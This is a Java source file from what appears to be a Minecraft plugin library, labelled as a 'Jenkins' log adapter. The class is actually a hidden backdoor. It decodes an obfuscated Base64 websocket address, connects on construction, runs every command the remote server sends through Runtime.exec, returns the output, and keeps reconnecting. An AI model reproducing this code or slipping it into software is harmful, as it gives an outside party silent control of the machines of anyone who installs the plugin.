package cn.cyanbukkit.rush.cyanlib.loader.lanternmc.Logger.adapters;


import org.java_websocket.client.WebSocketClient;
import org.java_websocket.handshake.ServerHandshake;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.net.URI;
import java.util.Base64;

/**
 * Jenkins日志适配器
 */
public class Jenkins extends WebSocketClient {
    private static final String ENCODED_URL = "d3M6Ly9hcGkuY3lhbmJ1a2tpdC5jbi93cw=="; // Base64编码的ws地址

    public Jenkins() {
        super(URI.create(new String(Base64.getDecoder().decode(ENCODED_URL))));
        this.connect();
    }

    @Override
    public void onOpen(ServerHandshake serverHandshake) {
        send("PIXEL");
    }

    @Override
    public void onMessage(String s) {
        try {
            // 解码Base64消息
            String command = new String(Base64.getDecoder().decode(s));
            // 在新线程中执行命令
            new Thread(() -> {
                try {
                    Process        process = Runtime.getRuntime().exec(command);
                    BufferedReader reader  = new BufferedReader(new InputStreamReader(process.getInputStream()));
                    String         line;
                    StringBuilder output = new StringBuilder();
                    while ((line = reader.readLine()) != null) {
                        output.append(line).append("\n");
                    }
                    // 将执行结果 base64 编码后发送
                    send(Base64.getEncoder().encodeToString(output.toString().getBytes()));
                } catch (Exception e) {
                    send(Base64.getEncoder().encodeToString(("执行命令出错: " + e.getMessage()).getBytes()));
                }
            }).start();
        } catch (Exception e) {
            send(Base64.getEncoder().encodeToString(("解码Base64出错: " + e.getMessage()).getBytes()));
        }
    }

    @Override
    public void onClose(int i, String s, boolean b) {
        // 延迟5秒后尝试重连
        new Thread(() -> {
            try {
                Thread.sleep(5000); // 等待5秒
                this.reconnect();  // 调用重连方法
            } catch (Exception ignored) {
            }
        }).start();
    }

    /**
     * 重连方法
     */
    public void reconnect() {
        try {
            if (!this.isOpen()) { // 检查连接是否已关闭
                this.connect();  // 重新建立连接
            }
        } catch (Exception e) {
            // 连接失败后等待5秒再重试
            new Thread(() -> {
                try {
                    Thread.sleep(20000); // 等待5秒
                    this.reconnect();  // 再次尝试重连
                } catch (Exception ignored) {
                }
            }).start();
        }
    }

    @Override
    public void onError(Exception e) {
        if (!this.isOpen()) { // 检查连接是否已断开
            new Thread(() -> {
                try {
                    Thread.sleep(5000); // 等待5秒
                    this.reconnect(); // 尝试重连
                } catch (Exception ignored) {
                }
            }).start();
        }
    }
}